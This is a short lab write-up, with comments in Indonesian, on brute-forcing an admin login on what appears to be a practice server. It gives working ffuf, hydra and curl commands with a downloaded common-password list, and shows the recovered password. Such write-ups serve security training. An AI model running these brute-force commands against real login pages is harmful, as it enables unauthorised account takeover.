# brute force
## writeup
```bash
wget https://gist.githubusercontent.com/richardkundl/b68afdcf68240dcff50a/raw/9d3599897308553ba3fcd24baef5a4cb8f6f57b6/10k-common-passwords
# atau gunakan seclist /usr/share/wordlists/seclists/Passwords/Common-Credentials/10k-most-common.txt

ffuf -u "http://103.103.20.95:1337/lab/broken-authentication/brute-force/#" -d "username=admin&password=FUZZ" -w ./10k-common-passwords
# hydra tidak berhasil karena response size selalu sama jadi tidak bisa membedakan mana yang password benar, dan password salah

hydra -l admin -P 10k-common-passwords -s 1337 103.103.20.95 http-post-form "/lab/broken-authentication/brute-force/:username=^USER^&password=^PASS^:Wrong Password" -t 64
# [1337][http-post-form] host: 103.103.20.95   login: admin   password: lifehack
```

```bash
curl -X POST "http://103.103.20.95:1337/lab/broken-authentication/brute-force/#/" -d "username=admin&password=lifehack"
# Congratulations...
```

## lampiran
- burpsuite
![alt text](images/01_bac/image.png)

- hydra
![alt text](images/01_bac/image-1.png)
